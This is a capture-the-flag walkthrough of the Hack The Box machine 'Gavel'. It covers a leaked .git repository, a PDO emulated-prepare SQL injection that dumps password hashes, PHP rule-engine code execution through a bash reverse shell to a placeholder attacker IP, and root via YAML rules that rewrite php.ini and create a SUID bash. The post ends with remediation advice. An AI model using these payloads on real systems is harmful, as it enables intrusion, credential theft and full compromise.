---
title: "Gavel"
date: 2026-03-07
tags: [linux, web, sqli, git-dumper, php, rce, yaml, suid, privesc]
difficulty: medium
platform: HTB
description: "Linux web box: exposed .git repo leaks PHP source revealing a SQLi, admin panel RCE via PHP rule engine, then privesc by abusing a root-run auction daemon that executes YAML-defined PHP rules."
summary: "An exposed .git repo reveals a SQL injection, and root’s auction daemon runs my PHP"
featured: false
scene: gavel
chain: [".git leak", "SQLi", "Rule engine RCE", "Auction daemon", "root"]
---

## Overview

| Field | Details |
|---|---|
| **Machine** | Gavel |
| **OS** | Linux |
| **Difficulty** | Medium |
| **Status** | Retired |

## TL;DR

- ffuf finds `/.git/` exposed on the web server
- git-dumper reconstructs source → SQL injection in `inventory.php`: `sort` lands in the query as a column name, `user_id` carries the payload
- SQLi dumps `auctioneer` bcrypt hash → john cracks it → admin panel access
- PHP reverse shell injected into "edit rule" field → shell as `www-data` → su to `auctioneer`
- Root daemon reads YAML files and executes PHP `rule` field → overwrite `php.ini` to unlock `system()` → SUID bash → root

## Tools Used

- nmapfullscan, ffuf, git-dumper, burpsuite, john, netcat, gavel-util

## Setup / Notes

```bash
echo "<ip> gavel.htb" | sudo tee -a /etc/hosts
```

---

## Recon

```bash
nmapfullscan 10.129.74.62
```

```
Nmap scan report for 10.129.74.62
Host is up (0.010s latency).

PORT   STATE SERVICE VERSION
22/tcp open  ssh     OpenSSH 8.9p1 Ubuntu 3ubuntu0.13 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey:
|   256 1f:de:9d:84:bf:a1:64:be:1f:36:4f:ac:3c:52:15:92 (ECDSA)
|_  256 70:a5:1a:53:df:d1:d0:73:3e:9d:90:ad:c1:aa:b4:19 (ED25519)
80/tcp open  http    Apache httpd 2.4.52
|_http-title: Did not follow redirect to http://gavel.htb/
Service Info: Host: gavel.htb; OS: Linux; CPE: cpe:/o:linux:linux_kernel
```

![nmap: ports 22 and 80 open](/images/writeups/gavel/nmap.png)

The scan of the 100 most common UDP ports did not find an open one. That leaves SSH and a website, and I had no login for SSH, so everything had to come from the website.

---

## Enumeration

`http://gavel.htb` is a working auction site where users bid on items:

![Gavel auction web app](/images/writeups/gavel/gavelwb1.png)

### Look for what the site does not link to

The site itself only shows the pages it wants me to see, so I let ffuf try common names. I added `.php`, because then it also finds the scripts.

```bash
ffuf -w /usr/share/seclists/Discovery/Web-Content/common.txt \
  -u http://gavel.htb/FUZZ -e .php
```

![ffuf results with .git, admin.php and inventory.php](/images/writeups/gavel/ffuf.png)

Key finds:
- `/admin.php`: admin dashboard (requires auth)
- `/inventory.php`: user inventory
- `/.git/`: exposed Git repository

### Download the source code through .git

The `.git` folder is where Git keeps the whole project, with every file and every earlier version. If the web server hands out that folder, I can rebuild the source code from it.

```bash
git-dumper http://gavel.htb/.git/ ./gavel-source
```

```
[-] Testing http://gavel.htb/.git/HEAD [200]
[-] Testing http://gavel.htb/.git/ [200]
[-] Fetching .git recursively
[-] Fetching http://gavel.htb/.gitignore [404]
[-] http://gavel.htb/.gitignore responded with status code 404
[-] Fetching http://gavel.htb/.git/ [200]
[-] Fetching http://gavel.htb/.git/logs/ [200]
[-] Fetching http://gavel.htb/.git/config [200]
[...]
```

![git-dumper extracting source](/images/writeups/gavel/git-dumper.png)

Now I had the full PHP source, and I could look for mistakes by reading instead of guessing.

### Find the SQL injection in the source

The vulnerability is in `inventory.php`:

```php
$sortItem = $_POST['sort'] ?? $_GET['sort'] ?? 'item_name';
$userId = $_POST['user_id'] ?? $_GET['user_id'] ?? $_SESSION['user']['id'];
$col = "`" . str_replace("`", "", $sortItem) . "`";
$itemMap = [];
$itemMeta = $pdo->prepare("SELECT name, description, image FROM items WHERE name = ?");
try {
    if ($sortItem === 'quantity') {
        $stmt = $pdo->prepare("SELECT item_name, item_image, item_description, quantity FROM inventory WHERE user_id = ? ORDER BY quantity DESC");
        $stmt->execute([$userId]);
    } else {
        $stmt = $pdo->prepare("SELECT $col FROM inventory WHERE user_id = ? ORDER BY item_name ASC");
        $stmt->execute([$userId]);
    }
    $results = $stmt->fetchAll(PDO::FETCH_ASSOC);
} catch (Exception $e) {
    $results = [];
}
```

This is what I read in that code:

- **Where the hole is**: `$userId` is bound with a `?`, so on its own it's safe. `$sortItem` isn't. It gets wrapped in backticks and pasted straight into the query as a column name, before `prepare()` ever sees it. Placeholders can only protect values, not column names.

- **The backtick handling**: The code strips backticks from `$sortItem`, so I can't simply break out of the column name. But it doesn't strip a `?`, and that turns out to be enough.

- **Why `?` matters**: By default PDO doesn't send real prepared statements to MySQL. It emulates them: PDO scans the query for `?` itself and pastes in the quoted value. If I get a `?` into the column name and PDO mistakes it for a placeholder, my `user_id` lands in the middle of the column name instead of in the `WHERE`.

- **The logic flow**: `sort=quantity` takes the first branch, where nothing is pasted into the query. Any other value reaches the second branch with `$col`, and that's the vulnerable one.

Back on `gavel.htb`, I made an account to test `/inventory.php`:

![Register page](/images/writeups/gavel/register-page.png)

---

## Foothold: from SQL injection to a shell

![inventory.php](/images/writeups/gavel/inventory.png)

### Build the payload

My goal was the `users` table, because that is where the usernames and password hashes are. This is the full request:

```
http://gavel.htb/inventory.php?user_id=x`+FROM+(SELECT+CONCAT(username,0x3a,password)+AS+`%27x`+from+users)y;--+-&sort=\?;--+-%00
```

The two parameters work together: `sort` plants the fake placeholder, `user_id` is what gets pasted into it. I will take it apart piece by piece.

```
&sort=\?;--+-%00
```
This becomes the column name, so the query PDO receives starts with ``SELECT `\?;-- -<NUL>` FROM inventory``. Normally PDO recognises everything between backticks as an identifier and ignores a `?` inside it. The null byte (`%00`) breaks that rule: PDO's scanner doesn't accept it inside an identifier, gives up on the backticks and reads the `?` as a placeholder. The `-- -` then makes PDO treat the rest of the line as a comment, including the real `?` in the `WHERE`. That leaves exactly one placeholder for exactly one value.

```
user_id=x`
```
PDO pastes this value where my `?` was, wrapped in single quotes. Backticks mean nothing inside a string, so PDO doesn't escape them. MySQL, however, is still reading a column name at that point, and my backtick closes it. The column is now called `\'x`: the backslash from `sort`, the quote PDO added, and my `x`.

```
+FROM+(SELECT+CONCAT(username,0x3a,password)+AS+`%27x`+from+users)y;
```
This is the part that does the work. I bring my own `FROM` with a subquery that pulls `username` and `password` from the `users` table, joined with a colon (`0x3a` is the hex code for `:`). The outer query asks for a column called `\'x`, so the subquery has to return one with that exact name. That's what the `%27` (`'`) is for: PDO escapes it to `\'`, and the alias becomes `\'x` too.

```
--+-
```
This is an SQL comment. It hides the closing quote PDO adds and everything left of the original query.

### Why this works

The original query was supposed to be:

```sql
SELECT `item_name` FROM inventory WHERE user_id = ? ORDER BY item_name ASC
```

But after PDO has filled in my value, MySQL receives this:

```sql
SELECT `\'x` FROM (SELECT CONCAT(username,0x3a,password) AS `\'x` from users)y;-- -';-- -<NUL>` FROM inventory WHERE user_id = ? ORDER BY item_name ASC
```

Everything after the first `-- -` is a comment. MySQL runs my subquery and the page shows the credentials as if they were inventory items.

### Read the hash from the page

I opened that URL in the browser, and the page shows the username and the hash:

![SQLi successful: auctioneer hash dumped](/images/writeups/gavel/sqli-succ.png)

The hash starts with `$2y$`, so it is bcrypt.

### Crack the hash

```bash
john --format=bcrypt --wordlist=/usr/share/wordlists/rockyou.txt auctioneer.hash
```

John found the password, and `auctioneer` could log in at `http://gavel.htb/admin.php`.

### Turn an auction rule into a shell

The admin panel lets me edit the rule of an auction. A rule decides if a bid is valid, and it is a piece of PHP that the server runs with every bid. So whoever may edit a rule may run code on the server.

![Admin panel](/images/writeups/gavel/webadmin.png)

![Edit rule field](/images/writeups/gavel/setting.png)

I replaced the rule with a reverse shell:

```php
system('bash -c "bash -i >& /dev/tcp/YOUR_IP/4444 0>&1"'); return true;
```

The page refreshes every second, so I had to paste and click Edit quickly. Then I started a listener:

```bash
nc -lvnp 4444
```

When I placed a bid on that auction, the server ran my rule:

```
Listening on 0.0.0.0 4444
Connection received on 10.129.74.62 39676
bash: cannot set terminal process group (1059): Inappropriate ioctl for device
bash: no job control in this shell
www-data@gavel:/var/www/html/gavel/includes$
```

![shell as www-data](/images/writeups/gavel/www%20data.png)

`www-data` is only the account of the web server. `auctioneer` also exists as a user on the machine, so I tried the cracked password there too, and it was the same.

```bash
su auctioneer
```

```
auctioneer@gavel:/var/www/html/gavel/includes$ cd /home/auctioneer
auctioneer@gavel:~$ ls
user.txt
```

![user.txt as auctioneer](/images/writeups/gavel/user.png)

---

## Privilege Escalation: the auction daemon

### Why this works

In `/opt/gavel/` there is a `sample.yaml` that shows how a new auction item is submitted:

```yaml
---
item:
  name: "Dragon's Feathered Hat"
  description: "A flamboyant hat rumored to make dragons jealous."
  image: "https://example.com/dragon_hat.png"
  price: 10000
  rule_msg: "Your bid must be at least 20% higher than the previous bid and sado isn't allowed to buy this item."
  rule: "return ($current_bid >= $previous_bid * 1.2) && ($bidder != 'sado');"
```

![sample.yaml](/images/writeups/gavel/sample-yaml.png)

There is the same `rule` field again, but this time a daemon reads it, and that daemon runs as root. When I submit an item, it tests the rule right away. That is the difference with the admin panel, where the web server ran my rule as `www-data`.

The sample puts the fields under `item:`, but `gavel-util` wants them at the top level, so I left that line out of my own files.

The owner did think of this. The file `/opt/gavel/.config/php/php.ini` blocks functions such as `system()` for these rules. But writing files is still allowed, and root may write everywhere, also in that same `php.ini`. So the first rule removes the restrictions, and the second one uses the freedom.

### Remove the PHP restrictions

The first item overwrites `php.ini`:

```bash
cat << 'EOF' > fix_ini.yaml
name: fixini
description: fix php ini
image: "x.png"
price: 1
rule_msg: "fixini"
rule: file_put_contents('/opt/gavel/.config/php/php.ini', "engine=On\ndisable_functions=\nopen_basedir=\n"); return false;
EOF

/usr/local/bin/gavel-util submit /home/auctioneer/fix_ini.yaml
```

The daemon tested the rule while I submitted it, so the file had already changed. I also placed a bid on the "fixini" auction, but that was not needed. I checked the result:

```bash
cat /opt/gavel/.config/php/php.ini
# disable_functions= and open_basedir= should now be empty
```

### Let root make a copy of bash

The second item copies bash and gives it the SUID bit. A program with that bit runs with the rights of its owner, and the owner is root.

```bash
cat << 'EOF' > rootshell.yaml
name: rootshell
description: make suid bash
image: "x.png"
price: 1
rule_msg: "rootshell"
rule: system('cp /bin/bash /opt/gavel/rootbash; chmod u+s /opt/gavel/rootbash'); return false;
EOF

/usr/local/bin/gavel-util submit /home/auctioneer/rootshell.yaml
```

Again the rule ran when I submitted it, and the file was there:

```bash
ls -l /opt/gavel/rootbash
# -rwsr-xr-x 1 root root ...
```

```bash
/opt/gavel/rootbash -p
```

Without `-p`, bash drops the extra rights when it starts.

```
rootbash-5.1# id
uid=1001(auctioneer) gid=1002(auctioneer) euid=0(root) groups=1002(auctioneer),1001(gavel-seller)
rootbash-5.1# ls /root/
root.txt  scripts
```

![root shell via SUID bash](/images/writeups/gavel/root.png)

![root.txt](/images/writeups/gavel/pwned.png)

---

## Lessons Learned

- Never expose `.git/` in production, the entire source history is recoverable with git-dumper
- Prepared statements only protect values, not identifiers. Check column names against an allowlist, and turn off PDO's emulated prepares (`PDO::ATTR_EMULATE_PREPARES`)
- "Rule engines" that execute user-controlled strings are RCE primitives; treat them accordingly
- php.ini sandboxing is only effective if the config file itself is unwritable
- A SUID copy of `/bin/bash` keeps working after the bug is fixed, so it has to be removed as well

If this were a real network, I would advise the owner to:

- Keep `.git` out of the web folder, and treat everything that was in it as leaked
- Check `sort` against a fixed list of column names
- Replace the PHP rules with a small set of fixed options, such as a minimum increase in percent
- Run the daemon as its own user instead of root, with a `php.ini` that this user cannot change
- Use a different password for the website and the Linux account

## References

- [git-dumper](https://github.com/arthaud/git-dumper)
- [SQLi in PDO](https://slcyber.io/research-center/a-novel-technique-for-sql-injection-in-pdos-prepared-statements/)
- [0xdf: Gavel, with a look inside the daemon](https://0xdf.gitlab.io/2026/03/14/htb-gavel.html)
- [Linux privilege escalation basics](https://delinea.com/blog/linux-privilege-escalation)
